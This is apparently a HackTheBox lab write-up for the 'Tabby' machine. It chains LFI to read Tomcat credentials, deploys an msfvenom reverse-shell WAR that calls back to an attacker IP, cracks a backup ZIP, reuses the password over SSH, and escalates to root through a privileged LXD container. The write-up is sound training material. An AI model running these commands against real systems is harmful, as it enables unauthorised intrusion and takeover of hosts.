---
title: "Tabby HackTheBox Writeup: Tomcat WAR Upload and LXD Escalation"
description: >-
  Tabby HackTheBox Easy Linux machine writeup covering Local File Inclusion
  (LFI), Abusing Tomcat Virtual Host Manager, Abusing Tomcat Text-Based Manager
  - Deploy Malicious War (Curl Method), LXD Exploi
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
  anchors:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - tabby
  - local-file-inclusion-lfi
  - abusing-tomcat-virtual-host-manager
  - lxd-exploitation-privilege-escalation
  - penetration-testing
  - privilege-escalation
---

# Tabby

{% embed url="https://app.hackthebox.com/machines/259" %}

{% hint style="warning" icon="cube" %}
**Skills:**

* Local File Inclusion (LFI)
* Apache Tomcat Manager deployment
* Password reuse and LXD group abuse
{% endhint %}

## Reconnaissance

Create a workspace for the machine.

```bash
mkdir Tabby
cd !$
mkt

settarget 10.129.5.156 Tabby
```

<figure><img src="../../../.gitbook/assets/image (1077).png" alt=""><figcaption></figcaption></figure>

The TTL of 64 indicates a Linux target. Add the hostname to `/etc/hosts`.

```bash
ping 10.129.5.156

nano /etc/hosts
```

```bash
10.129.5.156 megahosting.htb
```

### Nmap

Scan all open TCP ports.

```bash
nmap --open -p- -sS --min-rate 5000 -vvv -n -Pn 10.129.5.156 -oG allPorts
```

* 8080
* 22
* 80

<figure><img src="../../../.gitbook/assets/image (1078).png" alt=""><figcaption></figcaption></figure>

Scan the discovered ports for service versions and default scripts.

```bash
nmap -p22,80,8080 -sCV 10.129.5.156 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1093).png" alt=""><figcaption></figcaption></figure>

#### Port 80

<figure><img src="../../../.gitbook/assets/image (1095).png" alt=""><figcaption></figcaption></figure>

**Local File Inclusion**

The `news.php` `file` parameter is vulnerable to Local File Inclusion (LFI).

```bash
news.php?file=../../../../../etc/passwd
```

<figure><img src="../../../.gitbook/assets/image (1103).png" alt=""><figcaption></figcaption></figure>

#### Port 8080

<figure><img src="../../../.gitbook/assets/image (1111).png" alt=""><figcaption></figcaption></figure>

Tomcat 9 is installed. Its credentials are stored in:

* `/usr/share/tomcat9/etc/tomcat-users.xml`

<figure><img src="../../../.gitbook/assets/image (1113).png" alt=""><figcaption></figcaption></figure>

The Tomcat panel states that `CATALINA_HOME` is `/usr/share/tomcat9`.

The full path is:

```bash
/usr/share/tomcat9/etc/tomcat-users.xml
```

Use path traversal to retrieve the Tomcat credentials.

```bash
   <user username="tomcat" password="$3cureP4s5w0rd123!" roles="admin-gui,manager-script"/>
```

<figure><img src="../../../.gitbook/assets/image (1112).png" alt=""><figcaption></figcaption></figure>

Open the Tomcat Virtual Host Manager:

* [http://megahosting.htb:8080/host-manager/html](http://megahosting.htb:8080/host-manager/html)

The target runs Tomcat 9.0.31.

Sign in with the recovered credentials.

<figure><img src="../../../.gitbook/assets/image (1129).png" alt=""><figcaption></figcaption></figure>

This reference describes another method for exploiting Tomcat through Host Manager.

{% embed url="https://www.certilience.fr/blog/tomcat-exploit-variant-host-manager/" %}

### Initial access

#### Create a WAR file

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.15.2 LPORT=443 -f war -o reverse.war
```

<figure><img src="../../../.gitbook/assets/image (1155).png" alt=""><figcaption></figcaption></figure>

#### Deploy the WAR file

Deploy the WAR file with `curl`:

{% code overflow="wrap" %}
```bash
curl -s -u 'tomcat:$3cureP4s5w0rd123!' "http://megahosting.htb:8080/manager/text/deploy?path=/reverse" --upload-file reverse.war
```
{% endcode %}

#### Trigger the reverse shell

Listen on port `443`:

{% code overflow="wrap" %}
```bash
sudo nc -nlvp 443
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1156).png" alt=""><figcaption></figcaption></figure>

Browse to [http://megahosting.htb:8080/reverse](http://megahosting.htb:8080/reverse) to trigger the reverse shell.

<figure><img src="../../../.gitbook/assets/image (1157).png" alt=""><figcaption></figcaption></figure>

#### Stabilize the TTY

{% code overflow="wrap" %}
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Then press Ctrl+Z.
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```
{% endcode %}

### Privilege escalation

#### Inspect the web directory

Inspect `/var/www/html`. The `files` directory contains `16162020_backup.zip`.

Serve the archive from the target:

```bash
python3 -m http.server 655
```

<figure><img src="../../../.gitbook/assets/{CF8C7E91-3503-4E8C-9C9C-EEA6AABC5318}.png" alt=""><figcaption></figcaption></figure>

Download it from your machine:

```bash
wget http://megahosting.htb:655/files/16162020_backup.zip
```

#### Crack the ZIP archive

The ZIP archive is password-protected.

<figure><img src="../../../.gitbook/assets/image (1148).png" alt=""><figcaption></figcaption></figure>

Extract its hash with `zip2john`:

```bash
zip2john 16162020_backup.zip > hash
```

<figure><img src="../../../.gitbook/assets/image (1149).png" alt=""><figcaption></figcaption></figure>

Crack the hash with `john`:

```bash
john -w:/usr/share/SecLists/Passwords/Leaked-Databases/rockyou.txt hash
```

The recovered password is `admin@it`.

<figure><img src="../../../.gitbook/assets/image (1150).png" alt=""><figcaption></figcaption></figure>

Use the password to extract and inspect the archive.

<figure><img src="../../../.gitbook/assets/image (1151).png" alt=""><figcaption></figcaption></figure>

Extraction creates a `var` directory with few useful files. However, `admin@it` also authenticates as `ash` on the target.

```bash
ssh ash@megahosting.htb
```

#### User flag

<figure><img src="../../../.gitbook/assets/image (1152).png" alt=""><figcaption></figcaption></figure>

#### Exploit LXD group membership

The `ash` user belongs to the `lxd` group. This allows LXC to be abused for root access.

<figure><img src="../../../.gitbook/assets/image (2387).png" alt=""><figcaption></figcaption></figure>

LXD group membership allows a privileged container to mount the host filesystem.

#### Import an Alpine image

Build or download an Alpine LXD image on your machine. Serve the image:

```bash
python3 -m http.server 80
```

Download and import the image on the target:

```bash
cd /tmp
wget http://10.10.14.7/alpine-v3.13-x86_64-20210218_0139.tar.gz
export PATH=$PATH:/snap/bin
lxc image import alpine-v3.13-x86_64-20210218_0139.tar.gz --alias alpine
```

<figure><img src="../../../.gitbook/assets/{1C54AE33-E047-4798-8C04-ACDA4DDA239B}.png" alt=""><figcaption></figcaption></figure>

Create a privileged container and mount the host root filesystem:

```bash
lxc init alpine privesc -c security.privileged=true
lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
lxc start privesc
lxc exec privesc /bin/sh
```

The target root filesystem is now available at `/mnt/root`.

```bash
cat /mnt/root/root/root.txt
```

<figure><img src="../../../.gitbook/assets/{40FA85B2-C6C6-42B7-BA8B-3E519C7A01F9}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2388).png" alt=""><figcaption></figcaption></figure>

#### Root flag

<figure><img src="../../../.gitbook/assets/image (2389).png" alt=""><figcaption></figcaption></figure>
